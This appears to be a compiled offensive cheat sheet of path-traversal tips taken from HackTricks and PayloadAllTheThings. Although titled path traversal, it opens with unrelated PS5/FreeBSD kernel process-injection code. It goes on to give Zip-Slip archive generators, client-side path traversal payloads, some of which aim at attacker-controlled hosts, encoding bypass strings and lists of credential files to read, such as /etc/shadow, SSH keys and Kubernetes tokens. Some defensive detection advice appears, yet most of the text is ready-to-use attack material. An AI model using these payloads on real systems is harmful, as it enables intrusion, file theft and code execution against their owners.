# Path Traversal — Tips

62 tips, payloads and methodology notes.

## Additional FreeBSD kernel exploitation audit patterns

The PS5 technique above assumes you already have kernel R/W. Calif's 2026 FreeBSD audit released three useful **pre-R/W bug patterns** that are worth checking in native FreeBSD code paths as well:

> Source: HackTricks

---

## Copyin/copyout size confusion into a caller-owned stack buffer

When a helper chooses between a small **on-stack array** and a heap allocation, verify that **both** the allocation size and the later `copyin`/`copyout` length use the **element size**, not the pointer size. In the released `setcred(2)` LPE, a helper handling supplementary groups used `sizeof(pointer)` instead of `sizeof(gid_t)`, so a user-controlled group count copied `N*8` bytes into a caller frame that only reserved space for `N*4`-sized entries. Things worth checking during audit/exploitation: - Stack/heap dual paths such as `smallbuf` vs `malloc()` fallbacks. - Copies that start at an **interior pointer** like `buf + 1`; the bug may miss the saved return address but still smash nearby locals or callee-saved registers. - Whether the **privilege check happens after the copy**, turning a nominally privileged API into a reachable pre-check overflow. - Exact **version-specific frame layout**. The same source bug may exist on multiple FreeBSD releases while only one build is exploitable because the compiler output, local-variable ordering, or mitigation state changed.

> Source: HackTricks

---

## Redirected syscall numbers that are not re-validated before `sysent` lookup

Audit every path that can **translate or redirect a syscall number** (`SYS_syscall`, `SYS___syscall`, ptrace remote syscall helpers, compat/emulation wrappers). The important rule is: **bounds-check the final syscall number after redirection**, not just the original request. If the redirected value reaches `sv->sv_table[sc]` unchecked, adjacent kernel memory may be interpreted as a fake `struct sysent`: - `sy_call` can become an unintended kernel call target. - `sy_narg` can be turned into a later copyin/copyout overflow. - `sy_flags` / tracing metadata can expose secondary side effects. Extra things to look for: - `register_t` → `int` truncation or signedness bugs that enable **negative indices** as well as oversized positive ones. - A **safe native syscall path** elsewhere in the kernel that already performs the missing post-redirect check; diffing the safe and unsafe paths is often enough to spot the bug quickly.

> Source: HackTricks

---

## Embedded `selinfo` / poll waiter lifetime bugs that become linked-list writes

Any kernel object embedding `struct selinfo` (or related `knlist` state) must **drain waiters before the object is freed**. A common review pattern is: - object is reachable from `poll(2)` / `select(2)` / `kqueue(2)` - a wait path calls `selrecord()` - the final free path destroys the lock/object **without** `seldrain()` That leaves stale waiter metadata pointing into freed memory. If the freed slot is reclaimed with attacker-influenced data (Calif used `SCM_RIGHTS`-driven `filedescent` allocations against `procdesc`), the later timeout/cleanup path may run a stale `TAILQ_REMOVE()` or similar unlink logic on the reclaimed object. Why this matters: - list removal mutates **forward and backward pointers**, so reclaimed wait state can become a practical **kernel pointer write** primitive - the trigger may be delayed until **poll timeout**, **close**, or another async cleanup path, which helps reclaim the freed slot first - `selwakeup()` on one code path is **not enough** if another free path can skip it; what matters is that every terminal lifetime path drains the waiters before `free()` A good FreeBSD-specific grep set is: `selrecord`, `seldrain`, `selwakeup`, `knlist_destroy`, …

> Source: HackTricks

---

## Bypassing RW-only user mappings: vm_map PROT_EXEC flip

Userland mmap may be constrained to PROT_READ|PROT_WRITE. FreeBSD tracks a process’s address space in a vm_map of vm_map_entry nodes (BST plus list). Each entry carries protection and max_protection fields:

```c
struct vm_map_entry { struct vm_map_entry *prev,*next,*left,*right; vm_offset_t start, end, avail_ssize; vm_size_t adj_free, max_free; union vm_map_object object; vm_ooffset_t offset; vm_eflags_t eflags; vm_prot_t protection; vm_prot_t max_protection; vm_inherit_t inheritance; int wired_count; vm_pindex_t lastr; };
```

With kernel R/W you can locate the target’s vm_map and set entry->protection |= PROT_EXEC (and, if needed, entry->max_protection). Practical implementation notes: - Walk entries either linearly via next or using the balanced-tree (left/right) for O(log n) search by address range. - Pick a known RW region you control (scratch buffer or mapped file) and add PROT_EXEC so you can stage code or loader thunks. - PS5 SDK code provides helpers for fast map-entry lookup and toggling protections. This bypasses userland’s mmap policy by editing kernel-owned metadata directly.

> Source: HackTricks

---

## End-to-end pipeline (PS5 reference implementation)

A working implementation ships as a small TCP injector server plus a client script: - NineS server listens on TCP 9033 and receives a header containing the target process name followed by the ELF image:

```c
typedef struct __injector_data_t{ char proc_name[MAX_PROC_NAME]; Elf64_Ehdr elf_header; } injector_data_t;
```

- Python client usage:

```bash
python3 ./send_injection_elf.py SceShellUI hello_world.elf <PS5_IP>
```

Hello-world payload example (logs to klog):

```c
#include <stdio.h> #include <unistd.h> #include <ps5/klog.h> int main(){ klog_printf("Hello from PID %d\n", getpid()); return 0; }
```

> Source: HackTricks

---

## Elevate credentials for debugging (ucred)

On PS5, struct ucred includes an Authority ID field reachable via proc->p_ucred. Writing the debugger authority ID grants ptrace/mdbg over other processes:

```c
void set_ucred_to_debugger(){ struct proc* proc = get_proc_by_pid(getpid()); if (proc){ uintptr_t authid = 0; // read current (optional) uintptr_t ptrace_authid = 0x4800000000010003ULL; // debugger Authority ID kernel_copyout((uintptr_t)proc->p_ucred + 0x58, &authid, sizeof(uintptr_t)); kernel_copyin(&ptrace_authid, (uintptr_t)proc->p_ucred + 0x58, sizeof(uintptr_t)); free(proc); } }
```

- Offset 0x58 is specific to the PS5 firmware family and must be verified per version. - After this write, the injector can attach and instrument user processes via ptrace/mdbg.

> Source: HackTricks

---

## Process discovery via allproc

FreeBSD maintains a doubly-linked list of processes in kernel .data at allproc. With a kernel read primitive, iterate it to locate process names and PIDs:

```c
struct proc* find_proc_by_name(const char* proc_name){ uint64_t next = 0; kernel_copyout(KERNEL_ADDRESS_ALLPROC, &next, sizeof(uint64_t)); // list head struct proc* proc = malloc(sizeof(struct proc)); do{ kernel_copyout(next, (void*)proc, sizeof(struct proc)); // read entry if (!strcmp(proc->p_comm, proc_name)) return proc; kernel_copyout(next, &next, sizeof(uint64_t)); // advance next } while (next); free(proc); return NULL; } void list_all_proc_and_pid(){ uint64_t next = 0; kernel_copyout(KERNEL_ADDRESS_ALLPROC, &next, sizeof(uint64_t)); struct proc* proc = malloc(sizeof(struct proc)); do{ kernel_copyout(next, (void*)proc, sizeof(struct proc)); printf("%s - %d\n", proc->p_comm, proc->pid); kernel_copyout(next, &next, sizeof(uint64_t)); } while (next); free(proc); }
```

Notes: - KERNEL_ADDRESS_ALLPROC is firmware-dependent. - p_comm is a fixed-size name; consider pid->proc lookups if needed.

> Source: HackTricks

---

## FreeBSD ptrace RFI and vm_map PROT_EXEC bypass (PS5 case study) — Overview

This page documents a practical Unix/BSD usermode process/ELF injection technique on PlayStation 5 (PS5), which is based on FreeBSD. The method generalizes to FreeBSD derivatives when you already have kernel read/write (R/W) primitives. High level: - Patch the current process credentials (ucred) to grant debugger authority, enabling ptrace/mdbg on arbitrary user processes. - Find target processes by walking the kernel allproc list. - Bypass PROT_EXEC restrictions by flipping vm_map_entry.protection |= PROT_EXEC in the target’s vm_map via kernel data writes. - Use ptrace to perform Remote Function Invocation (RFI): suspend a thread, set registers to call arbitrary functions inside the target, resume, collect return values, and restore state. - Map and run arbitrary ELF payloads inside the target using an in-process ELF loader, then spawn a dedicated thread that runs your payload and triggers a breakpoint to detach cleanly. PS5 hypervisor mitigations worth noting (contextualized for this technique): - XOM (execute-only .text) prevents reading/writing kernel .text. - Clearing CR0.WP or disabling CR4.SMEP causes a hypervisor vmexit (crash). Only data-only kernel writes are viable. - …

> Source: HackTricks

---

## Practical considerations

- Offsets and constants (allproc, ucred authority offset, vm_map layout, ptrace/mdbg details) are firmware-specific and must be updated per release. - Hypervisor protections force data-only kernel writes; do not attempt to patch CR0.WP or CR4.SMEP. - JIT memory is an alternative: some processes expose PS5 JIT APIs to allocate executable pages. The vm_map protection flip removes the need to rely on JIT/mirroring tricks. - Keep register save/restore robust; on failure, you can deadlock or crash the target.

> Source: HackTricks

---

## Threaded stager and clean detach

A minimal stager inside the target creates a new pthread that runs the ELF’s main and then triggers int3 to signal the injector to detach:

```c
int __attribute__((section(".stager_shellcode$1"))) stager(SCEFunctions* functions){ pthread_t thread; functions->pthread_create_ptr(&thread, 0, (void*(*)(void*))functions->elf_main, functions->payload_args); asm("int3"); return 0; }
```

- The SCEFunctions/payload_args pointers are provided by the loader/SDK glue. - After the breakpoint and detach, the payload continues in its own thread.

> Source: HackTricks

---

## Additional Affected / Historical Cases

* 2018 – Massive *Zip-Slip* advisory by Snyk affecting many Java/Go/JS libraries. * 2025 – HashiCorp `go-slug` (CVE-2025-0377) TAR extraction traversal in slugs (fixed in v0.16.3). * Any custom extraction logic that validates header strings but not link targets and the final filesystem path used for each write.

> Source: HackTricks

---

## Advanced Archive-Breakout Primitives

Treat extraction as a sequence of filesystem mutations, not as independent filename checks. An entry that is safe when parsed can become unsafe after an earlier member creates or replaces a link; the same issue appears when an extractor caches a directory as safe and later changes its type.

> Source: HackTricks

---

## Filesystem-equivalence collisions

Compare names using the semantics of the filesystem that will receive them. Useful differential cases include `LINK` versus `link` on case-insensitive filesystems, NFC versus NFD Unicode spellings, compatibility-equivalent names such as `ﬁle` versus `file`, duplicate members that change a path from directory to symlink, and backslashes interpreted as separators only on Windows. Also test ADS-bearing names on NTFS. These cases can make the validator see two paths while the filesystem resolves one. A compact corpus should therefore test ordered combinations of **directory → symlink → child**, **symlink → colliding regular file**, **hardlink → colliding regular file**, mixed `/` and `\`, absolute/rooted names, and compressed wrappers such as `.tar.gz`. Run it only in a disposable VM/container and watch both the destination and the intended outside canary path. ZIP-specific structural ambiguity can make a pre-scan and the real extractor observe different entry names or trees. See [Local-header vs central-directory parser …

> Source: HackTricks

---

## Link pivots and entry collisions

* **Symlink write-through**: create `pivot -> /tmp`, then extract a regular member as `pivot/PWNED.txt`. If the extractor follows the first member while materialising the second, the write escapes without `..` in the second name. * **Directory-cache/TOCTOU collision**: emit directory `d/sub/`, replace `d/sub` with a symlink to `/tmp`, then emit `d/sub/PWNED.txt`. This targets extractors that validate or cache the directory once and do not re-check it before the final write. * **Hardlink read/overwrite**: TAR and RAR can represent hardlinks. A hardlink to an existing host file may expose its contents if a later component serves the extracted name; a colliding regular entry can instead overwrite the linked inode. This is limited by same-filesystem and OS hardlink-permission rules. * **Pre-existing or cross-archive pivot**: retry with a non-empty destination. One archive can plant a link and a later extraction can write through it even if each archive passes a stateless header-name check.

> Source: HackTricks

---

## Detection Tips

* **Static inspection** – List both member names and link targets. Flag `../`, `..\\`, absolute/rooted paths, symlinks, hardlinks, special files, duplicate names, type changes, and case/Unicode-equivalent collisions. Preserve entry order during review because the exploit may depend on earlier members.

```bash
bsdtar -tvf suspect.tar # ordered TAR members, types and link targets 7z l -slt suspect.7z # technical metadata, one field per line zipinfo -v suspect.zip # ZIP central-directory metadata and offsets
```

* **Canonicalisation** – Ensure the resolved parent plus final basename remains beneath the resolved destination (compare path components, not a raw string prefix). Re-check after every preceding member; a one-time `realpath(join(dest, name))` test is vulnerable to link replacement and may fail for a not-yet-created leaf. * **Sandbox extraction** – Decompress into a fresh, disposable directory using an extractor with path/symlink checks (for example, bsdtar's default secure checks or 7-Zip ≥ 25.00), then verify the resulting tree contains no outward links. Isolation must prevent an already-triggered escape from reaching host paths. * **Downstream reads matter** – A surviving …

> Source: HackTricks

---

## 7-Zip ZIP symlink traversal → RCE (CVE-2025-11001 / ZDI-25-949)

* **Bug**: ZIP entries that are **symbolic links** were dereferenced during extraction, letting attackers escape the destination directory and overwrite arbitrary paths. User interaction is just *opening/extracting* the archive. * **Affected**: 7-Zip builds before **25.00**. The symbolic-link processing flaw was fixed in **25.00** (July 2025) and later. * **Impact path**: Overwrite `Start Menu/Programs/Startup` or service-run locations → code runs at next logon or service restart. * **Quick symlink-handling fixture (Linux)**:

```bash
mkdir -p /tmp/archive-slip-test /tmp/archive-slip-outside ln -s /tmp/archive-slip-outside /tmp/archive-slip-test/evil cd /tmp/archive-slip-test zip -y exploit.zip evil # -y preserves symlinks 7z x exploit.zip -o/tmp/archive-slip-target
```

This archive contains a symlink entry pointing outside the extraction directory; use a disposable target and verify that the extractor does not follow it. A write-through test also needs a regular-file entry beneath the symlink.

> Source: HackTricks

---

## CPython filtered TAR extraction bypass (CVE-2026-11940)

Even `tarfile.extractall(filter="data")` and `filter="tar"` have had link-order bypasses. In this case, a hardlink referenced a symlink archived at a deeper path; fallback extraction validated the relative symlink at that deep location but recreated it at the hardlink's shallower location, where the same relative target escaped. This is a useful general test: make validation and materialisation disagree about the base directory or final member type.

> Source: HackTricks

---

## Go mholt/archiver `Unarchive()` symlink collision (CVE-2025-3445)

* **Bug**: `archiver.Unarchive()` can extract a ZIP symlink and then dereference it when a later regular member has the same name, turning an apparently in-root write into an out-of-root write. * **Affected**: `github.com/mholt/archiver` ≤ 3.5.1 (project now deprecated). * **Fix**: Switch to `mholt/archives` ≥ 0.1.0 or reject links and re-resolve every destination immediately before opening it. * **Minimal collision generator** (then call `archiver.Unarchive("exploit.zip", "/tmp/safe")`):

```python
import zipfile with zipfile.ZipFile("exploit.zip", "w") as z: link = zipfile.ZipInfo("./x") link.create_system = 3 link.external_attr = 0o120777 << 16 z.writestr(link, "../../../tmp/PWNED") z.writestr("./x", b"owned\n")
```

> Source: HackTricks

---

## Node `tar` hardlink target escape through a symlink chain (GHSA-83g3-92jg-28cx)

The Node.js `tar` package's `tar.extract()` accepted a hardlink whose target looked lexically contained but resolved outside the extraction root through two earlier symlinks. The attack works with the default extraction options: destination-parent checks covered the hardlink's in-root name, while the hardlink target was passed to the filesystem without resolving the complete chain for containment. `tar` ≤ 7.5.7 is affected; 7.5.8 patches the issue. The important test fixture is the **ordered relationship** between members, not these literal names:

```text
a/b/c/up -> ../.. (symlink) a/b/escape -> c/up/../.. (symlink) exfil => a/b/escape/<path-from-parent> (hardlink)
```

If extraction succeeds, `exfil` remains visibly inside the output tree but shares an inode with the chosen outside file; reading it leaks that file and writing it modifies the original. This bypass illustrates why checking only the final pathname, stripping absolute prefixes, or blocking `..` in the hardlink header is insufficient: validate link targets after applying all previously extracted filesystem state.

> Source: HackTricks

---

## Archive Extraction Path Traversal ("Zip-Slip") — Overview

Many archive formats (ZIP, RAR, TAR, 7-ZIP, etc.) allow each entry to carry its own **internal path**. When an extraction utility blindly honours that path, a crafted filename containing `..` or an **absolute path** (e.g. `C:\Windows\System32\`) will be written outside of the user-chosen directory. This class of vulnerability is widely known as *Zip-Slip* or **archive extraction path traversal**. Consequences range from overwriting arbitrary files to directly achieving **remote code execution (RCE)** by dropping a payload in an **auto-run** location such as the Windows *Startup* folder.

> Source: HackTricks

---

## Real-World Example – WinRAR ≤ 7.12 (CVE-2025-8088)

WinRAR for Windows and its Windows RAR/UnRAR components failed to validate filenames during extraction. The flaw used NTFS alternate data streams (ADS) to bypass the selected extraction path and write files to unintended locations. A malicious RAR archive containing an entry such as:

```text
..\..\..\Users\victim\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\payload.lnk
```

would end up **outside** the selected output directory and inside the user’s *Startup* folder. ESET observed malicious LNK files being unpacked there and executed at user logon, providing persistence and a path to RCE.

> Source: HackTricks

---

## Crafting a PoC Archive (Linux/Mac)

Because CVE-2025-8088 uses a traversal path in an ADS name, use a purpose-built generator to create the RAR, then test extraction only in an isolated lab with a vulnerable WinRAR build.

> Source: HackTricks

---

## Observed Exploitation in the Wild

ESET reported RomCom (Storm-0978/UNC2596) spear-phishing campaigns that attached RAR archives abusing CVE-2025-8088 to deploy customised backdoors and facilitate ransomware operations.

> Source: HackTricks

---

## .NET `Path.Combine` + `ZipArchive` traversal

A common .NET anti-pattern is combining the intended destination with **user-controlled** `ZipArchiveEntry.FullName` and extracting without path normalisation:

```csharp
using (var zip = ZipFile.OpenRead(zipPath)) { foreach (var entry in zip.Entries) { var dest = Path.Combine(@"C:\samples\queue\", entry.FullName); // drops base if FullName is absolute entry.ExtractToFile(dest); } }
```

- If `entry.FullName` starts with `..\\` it traverses; if it is an **absolute path** the left-hand component is discarded entirely, yielding an **arbitrary file write** as the extraction identity. - Proof-of-concept archive to write into a sibling `app` directory watched by a scheduled scanner:

```python
import zipfile with zipfile.ZipFile("slip.zip", "w") as z: z.writestr("../app/0xdf.txt", "ABCD")
```

Dropping that ZIP into the monitored inbox results in `C:\samples\app\0xdf.txt`, proving traversal outside `C:\samples\queue\` and enabling follow-on primitives (e.g., DLL hijacks).

> Source: HackTricks

---

## Basic Information

A client-side path traversal (CSPT), also called **on-site request forgery (OSRF)**, occurs when attacker-controlled data is inserted into a URL path used by client-side code. By injecting dot segments such as `../`, an attacker can make the victim's browser send an authenticated request to a different path on the same origin. The request may carry cookies, JavaScript-added authorization headers, or a client certificate, depending on how the application constructs it. Typical sources (data you control) include route parameters, stored values, and UI-controlled path fragments: - Route parameters that get concatenated into `fetch()` or XHR paths (React Router, Next.js dynamic routes, Vue router params, Angular `ActivatedRoute`). - Stored values (profile slugs, document IDs) that are interpolated into paths inside background jobs, service workers, or WebSocket URLs. - UI gadgets (download/export buttons, image galleries) that append user-controlled fragments or file extensions to API endpoints before the request is dispatched. Typical sinks (where the traversal lands) include request builders and navigation or resource-loading APIs: - Frontend API wrappers that prepend `/api/` or …

> Source: HackTricks

---

## Common impacts & chains

- **CSPT ➜ CSRF/OSRF**: hijack authenticated `POST/PUT/DELETE` calls by escaping the intended resource path, then re-entering sensitive endpoints (password reset, payment approval, access revocation). Combine with the [CSRF](csrf-cross-site-request-forgery.md) checklist to escalate. - **CSPT ➜ cache deception / poisoning**: serve attacker-controlled JSON from public CDN keys and replay it unauthenticated. See [Cache Poisoning and Cache Deception](cache-deception/README.md). - **CSPT ➜ Open Redirect ➜ XSS/SSRF**: traversal lands on an open redirect endpoint, which then bounces to attacker infrastructure that serves malicious JS or SSRF payloads. Chain with [Open Redirect](open-redirect.md) abuses.

> Source: HackTricks

---

## Example findings

- In [**this writeup**](https://erasec.be/blog/client-side-path-manipulation/), it was possible to **change the invite URL** so it would end up **canceling a card**. - In [**this writeup**](https://mr-medi.github.io/research/2022/11/04/practical-client-side-path-traversal-attacks.html), it was possible to combine a **client side path traversal via CSS** (it was possible to change the path where a CSS resource was loaded from) with an **open redirect** to load the CSS resource from an **attacker controlled domain**. - In [**this writeup**](https://blog.doyensec.com/2024/07/02/cspt2csrf.html), it's possible to see a technique on how to abuse CSPT **to perform a CSRF attack**. This is done by **monitoring all the data** that an attacker can control (URL path, parameters, fragment, data injected in the DB...) **and the sinks** this data ends (requests being performed). - Use the **Eval Villain** browser extension to monitor attacker-controlled sources as they reach JavaScript sinks. - Use the **CSPT Playground** to practice the technique. - See Doyensec's tutorial for a worked Eval Villain and CSPT Playground workflow.

> Source: HackTricks

---

## Instrumenting SPA sinks manually

Dropping a short snippet in DevTools helps surface hidden traversals while you interact with the UI:

```javascript
(() => { const origFetch = window.fetch; window.fetch = async function (input, init) { if (typeof input === "string" && /\.\.\//.test(input)) { console.log("[CSPT candidate]", input, init?.method || "GET"); debugger; } return origFetch.apply(this, arguments); }; })();
```

- Add similar wrappers around `XMLHttpRequest.prototype.open`, `history.pushState`, and framework-specific routers (e.g., `next/router`). Watching for `init.credentials === "include"` quickly narrows down requests that carry session cookies. - If the app stores routing hints in IndexedDB/localStorage, edit those entries with traversal payloads and reload—the mutated state is often reinjected into requests pre-hydration.

> Source: HackTricks

---

## Lab & payload rehearsal

- Spin up the CSPT Playground via `docker compose up` and practice chaining traversal ➜ CSRF ➜ stored XSS flows without touching the target. Reproducing the target’s router structure locally makes it easier to craft shareable PoCs. - Maintain a scratchpad of successful dot-segment variations (`..;/`, `%2e%2e/`, `%2e./%2e/`, UTF-8 homoglyphs) and suffix tricks (`.css`, `.json`, `;` matrix params) you observed during recon so you can replay them quickly when a new sink appears.

> Source: HackTricks

---

## Passive discovery with intercepting proxies

- **Correlate sources/sinks automatically**: the [CSPT Burp extension](https://github.com/doyensec/CSPTBurpExtension) parses your proxy history, clusters parameters that are later reflected inside other requests’ paths, and can reissue proof-of-concept URLs with canary tokens to confirm exploitable traversals. After loading the JAR, set the `Source Scope` to client parameters (e.g., `id`, `slug`) and the `Sink Methods` to `GET, POST, DELETE` so the extension highlights dangerous request builders. You can export all suspect sources with an embedded canary to validate them in bulk. - **Look for double-URL-decoding**: while browsing with Burp or ZAP, watch for `/api/%252e%252e/` patterns that get normalized by the frontend before hitting the network—these usually show up as base64-encoded JSON bodies referencing route state and are easy to overlook without an automated scanner.

> Source: HackTricks

---

## Payload cookbook

| Goal | Payload pattern | Notes | | --- | --- | --- | | Hit sibling API under same origin | `?doc=../../v1/admin/users` | Works when routers simply concatenate `/${doc}`. Add `.json` if CDN only caches static-looking assets. | | Force SPA to follow open redirect | `?next=..%2f..%2f..%2flogin/callback/%3FreturnUrl=https://attacker.tld/x` | Combine with trusted redirectors listed in target’s codebase. Chain with [Open Redirect](open-redirect.md). | | Abuse extension-based CDN cache | `?file=../../v1/token.css` | CDN may treat `.css` as static and cache secrets returned as JSON. | | CSRF via verb change | `?action=../../payments/approve/.json&_method=POST` | Some routers accept `_method` overrides; pair with traversal to re-target destructive endpoints. |

> Source: HackTricks

---

## Recent case studies (2025)

- **Grafana CVE-2025-4123** – A CSPT in the frontend's handling of `/public/plugins/<plugin-id>/...` paths could be chained with an open redirect to load an attacker-controlled plugin module, producing XSS in a victim's browser. The attack does not require Editor permissions, and Grafana states that it also works when anonymous access is enabled; successful exploitation can lead to session hijacking or complete account takeover. A schematic path has the form `https://grafana.example.com/public/plugins/../../../../..//attacker.example/poc/module.js`; exact normalization and plugin-ID requirements depend on the release. With the optional Grafana Image Renderer installed, the same path manipulation can instead provide full-read SSRF. Grafana reported that the issue affected supported releases and older versions going back to at least Grafana 8; it was fixed in 10.4.18+security-01, 11.2.9+security-01, 11.3.6+security-01, 11.4.4+security-01, 11.5.4+security-01, and 12.0.0+security-01.

> Source: HackTricks

---

## Client Side Path Traversal

> Client-Side Path Traversal (CSPT), sometimes also referred to as "On-site Request Forgery," is a vulnerability that can be exploited as a tool for CSRF or XSS attacks. > It takes advantage of the client side's ability to make requests using fetch to a URL, where multiple "../" characters can be injected. After normalization, these characters redirect the request to a different URL, potentially leading to security breaches. > Since every request is initiated from within the frontend of the application, the browser automatically includes cookies and other authentication mechanisms, making them available for exploitation in these attacks.

> Source: PayloadAllTheThings

---

## CSPT to XSS

A post-serving page calls the fetch function, sending a request to a URL with attacker-controlled input which is not properly encoded in its path, allowing the attacker to inject `../` sequences to the path and make the request get sent to an arbitrary endpoint. This behavior is referred to as a CSPT vulnerability. **Example**: * The page `https://example.com/static/cms/news.html` takes a `newsitemid` as parameter * Then fetch the content of `https://example.com/newitems/<newsitemid>` * A text injection was also discovered in `https://example.com/pricing/default.js` via the `cb` parameter * Final payload is `https://example.com/static/cms/news.html?newsitemid=../pricing/default.js?cb=alert(document.domain)//`

> Source: PayloadAllTheThings

---

## Directory Traversal

> Path Traversal, also known as Directory Traversal, is a type of security vulnerability that occurs when an attacker manipulates variables that reference files with “dot-dot-slash (../)” sequences or similar constructs. This can allow the attacker to access arbitrary files and directories stored on the file system.

> Source: PayloadAllTheThings

---

## ASP NET Cookieless

When cookieless session state is enabled. Instead of relying on a cookie to identify the session, ASP.NET modifies the URL by embedding the Session ID directly into it. For example, a typical URL might be transformed from: `http://example.com/page.aspx` to something like: `http://example.com/(S(lit3py55t21z5v55vlm25s55))/page.aspx`. The value within `(S(...))` is the Session ID. | .NET Version | URI | | ------------ | -------------------------- | | V1.0, V1.1 | /(XXXXXXXX)/ | | V2.0+ | /(S(XXXXXXXX))/ | | V2.0+ | /(A(XXXXXXXX)F(YYYYYYYY))/ | | V2.0+ | ... | We can use this behavior to bypass filtered URLs. * If your application is in the main folder

```ps1
/(S(X))/ /(Y(Z))/ /(G(AAA-BBB)D(CCC=DDD)E(0-1))/ /(S(X))/admin/(S(X))/main.aspx /(S(x))/b/(S(x))in/Navigator.dll
```

* If your application is in a subfolder

```ps1
/MyApp/(S(X))/ /admin/(S(X))/main.aspx /admin/Foobar/(S(X))/../(S(X))/main.aspx
```

| CVE | Payload | | -------------- | ---------------------------------------------- | | CVE-2023-36899 | /WebForm/(S(X))/prot/(S(X))ected/target1.aspx | | - | /WebForm/(S(X))/b/(S(X))in/target2.aspx | | CVE-2023-36560 | /WebForm/pro/(S(X))tected/target1.aspx/(S(X))/ | | - | …

> Source: PayloadAllTheThings

---

## Java URL Protocol

Java's URL protocol when `new URL('')` is used allows the format `url:URL`

```powershell
url:file:///etc/passwd url:http://127.0.0.1:8080
```

> Source: PayloadAllTheThings

---

## UNC Share

A UNC (Universal Naming Convention) share is a standard format used to specify the location of resources, such as shared files, directories, or devices, on a network in a platform-independent manner. It is commonly used in Windows environments but is also supported by other operating systems. An attacker can inject a **Windows** UNC share (`\\UNC\share\name`) into a software system to potentially redirect access to an unintended location or arbitrary file.

```powershell
\\localhost\c$\windows\win.ini
```

Also the machine might also authenticate on this remote share, thus sending an NTLM exchange.

> Source: PayloadAllTheThings

---

## Directory Traversal — Methodology

We can use the `..` characters to access the parent directory, the following strings are several encoding that can help you bypass a poorly implemented filter.

```powershell
../ ..\ ..\/ %2e%2e%2f %252e%252e%252f %c0%ae%c0%ae%c0%af %uff0e%uff0e%u2215 %uff0e%uff0e%u2216
```

> Source: PayloadAllTheThings

---

## Mangled Path

Sometimes you encounter a WAF which remove the `../` characters from the strings, just duplicate them.

```powershell
..././ ...\.\
```

**Example:**: Mirasys DVMS Workstation <=5.12.6

```ps1
/.../.../.../.../.../.../.../.../.../windows/win.ini
```

> Source: PayloadAllTheThings

---

## NULL Bytes

A null byte (`%00`), also known as a null character, is a special control character (0x00) in many programming languages and systems. It is often used as a string terminator in languages like C and C++. In directory traversal attacks, null bytes are used to manipulate or bypass server-side input validation mechanisms. **Example:** Homematic CCU3 CVE-2019-9726

```js
/.%00./.%00./etc/passwd
```

**Example:** Kyocera Printer d-COPIA253MF CVE-2020-23575

```js
/wlmeng/../../../../../../../../../../../etc/passwd%00index.htm
```

> Source: PayloadAllTheThings

---

## Overlong UTF-8 Unicode Encoding

The UTF-8 standard mandates that each codepoint is encoded using the minimum number of bytes necessary to represent its significant bits. Any encoding that uses more bytes than required is referred to as "overlong" and is considered invalid under the UTF-8 specification. This rule ensures a one-to-one mapping between codepoints and their valid encodings, guaranteeing that each codepoint has a single, unique representation. | Character | Encoded | | --------- | ------------------------------- | | `.` | `%c0%2e`, `%e0%40%ae`, `%c0%ae` | | `/` | `%c0%af`, `%e0%80%af`, `%c0%2f` | | `\` | `%c0%5c`, `%c0%80%5c` |

> Source: PayloadAllTheThings

---

## Reverse Proxy URL Implementation

Nginx treats `/..;/` as a directory while Tomcat treats it as it would treat `/../` which allows us to access arbitrary servlets.

```powershell
..;/
```

**Example**: Pascom Cloud Phone System CVE-2021-45967 A configuration error between NGINX and a backend Tomcat server leads to a path traversal in the Tomcat server, exposing unintended endpoints.

```js
/services/pluginscript/..;/..;/..;/getFavicon?host=
```

> Source: PayloadAllTheThings

---

## Linux Files

* Operating System and Informations

```powershell
/etc/issue /etc/group /etc/hosts /etc/motd
```

* Processes

```ps1
/proc/[0-9]*/fd/[0-9]* # first number is the PID, second is the filedescriptor /proc/self/environ /proc/version /proc/cmdline /proc/sched_debug /proc/mounts
```

* Network

```ps1
/proc/net/arp /proc/net/route /proc/net/tcp /proc/net/udp
```

* Current Path

```ps1
/proc/self/cwd/index.php /proc/self/cwd/main.py
```

* Indexing

```ps1
/var/lib/mlocate/mlocate.db /var/lib/plocate/plocate.db /var/lib/mlocate.db
```

* Credentials and history

```ps1
/etc/passwd /etc/shadow /home/$USER/.bash_history /home/$USER/.ssh/id_rsa /etc/mysql/my.cnf
```

* Kubernetes

```ps1
/run/secrets/kubernetes.io/serviceaccount/token /run/secrets/kubernetes.io/serviceaccount/namespace /run/secrets/kubernetes.io/serviceaccount/certificate /var/run/secrets/kubernetes.io/serviceaccount
```

> Source: PayloadAllTheThings

---

## Windows Files

The files `license.rtf` and `win.ini` are consistently present on modern Windows systems, making them a reliable target for testing path traversal vulnerabilities. While their content isn't particularly sensitive or interesting, they serves well as a proof of concept.

```powershell
C:\Windows\win.ini C:\windows\system32\license.rtf
```

A list of files / paths to probe when arbitrary files can be read on a Microsoft Windows operating system: [soffensive/windowsblindread](https://github.com/soffensive/windowsblindread)

```powershell
c:/inetpub/logs/logfiles c:/inetpub/wwwroot/global.asa c:/inetpub/wwwroot/index.asp c:/inetpub/wwwroot/web.config c:/sysprep.inf c:/sysprep.xml c:/sysprep/sysprep.inf c:/sysprep/sysprep.xml c:/system32/inetsrv/metabase.xml c:/sysprep.inf c:/sysprep.xml c:/sysprep/sysprep.inf c:/sysprep/sysprep.xml c:/system volume information/wpsettings.dat c:/system32/inetsrv/metabase.xml c:/unattend.txt c:/unattend.xml c:/unattended.txt c:/unattended.xml c:/windows/repair/sam c:/windows/repair/system
```

> Source: PayloadAllTheThings

---

## Path Traversal — File Read via filename parameter — Overview

Application passes user-controlled filename parameter to a filesystem read function without proper sanitization, allowing an attacker to traverse out of the intended directory and read arbitrary files (e.g. /etc/passwd).

---

## Path Traversal — File Read via filename parameter — Tools

- curl
- Burp Suite Pro
- ffuf

---

## Path Traversal — File Read via filename parameter — Input vectors

- filename= query parameter
- path= query parameter
- file= query parameter
- download= query parameter
- image= query parameter
- Multipart form upload path fields

---

## Path Traversal — File Read via filename parameter — Bypass techniques

- Non-recursive strip bypass: ....// → after stripping ../ becomes ../
- Start-of-path validation bypass: prefix with expected path e.g. /var/www/images/../../../etc/passwd
- Superfluous URL-decode bypass: double-encode slash as %252f — app strips ../ before decoding, then OS decodes %2f to /
- Null byte bypass (legacy PHP): ../../../etc/passwd%00.jpg
- Unicode/overlong encoding: %c0%af = / in overlong UTF-8
- Backslash on Windows: ..\..\..\windows\win.ini

---

## Tools

* [wireghoul/dotdotpwn](https://github.com/wireghoul/dotdotpwn) - The Directory Traversal Fuzzer

    ```powershell
    perl dotdotpwn.pl -h 10.10.10.10 -m ftp -t 300 -f /etc/shadow -s -q -b
    ```

---

## Methodology — URL Encoding

